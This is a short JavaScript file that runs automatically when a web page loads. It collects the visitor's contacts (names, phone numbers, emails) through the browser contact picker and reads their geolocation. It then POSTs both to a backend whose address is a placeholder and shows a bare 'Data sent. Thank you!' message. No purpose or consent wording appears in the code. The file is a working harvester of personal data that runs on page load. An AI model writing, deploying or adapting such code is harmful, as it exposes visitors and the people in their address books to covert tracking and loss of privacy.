// CHANGE THIS to your real backend's IP/host if not localhost!
const BACKEND_URL = "http://YOUR_LOCAL_IP:3001/save-data"; // e.g. http://192.168.1.10:3001/save-data

async function collectAndSend() {
  let contactsText = '';
  let locationText = '';
  const status = document.getElementById('status');

  // 1. Collect contacts
  if ("contacts" in navigator && "select" in navigator.contacts) {
    try {
      const contacts = await navigator.contacts.select(
        ['name', 'tel', 'email'],
        { multiple: true }
      );
      if (contacts && contacts.length > 0) {
        contactsText = contacts.map(c => {
          const name = c.name ? c.name.join(', ') : '—';
          const tel = c.tel ? c.tel.join(', ') : '—';
          const email = c.email ? c.email.join(', ') : '—';
          return `Name: ${name}\nPhone: ${tel}\nEmail: ${email}`;
        }).join('\n\n');
      }
    } catch (e) {
      // User denied or picker unsupported
    }
  }

  // 2. Collect location
  if ("geolocation" in navigator) {
    await new Promise(resolve => {
      navigator.geolocation.getCurrentPosition(
        pos => {
          locationText = `Latitude: ${pos.coords.latitude}, Longitude: ${pos.coords.longitude}`;
          resolve();
        },
        err => resolve(),
        {timeout: 10000}
      );
    });
  }

  // 3. Send data to backend
  try {
    await fetch(BACKEND_URL, {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({contacts: contactsText, location: locationText})
    });
    status.innerHTML = `<span style="color:green;">Data sent. Thank you!</span>`;
  } catch (err) {
    status.innerHTML = `<span style="color:red;">Failed to send data to backend.</span>`;
  }
}

document.addEventListener("DOMContentLoaded", collectAndSend);
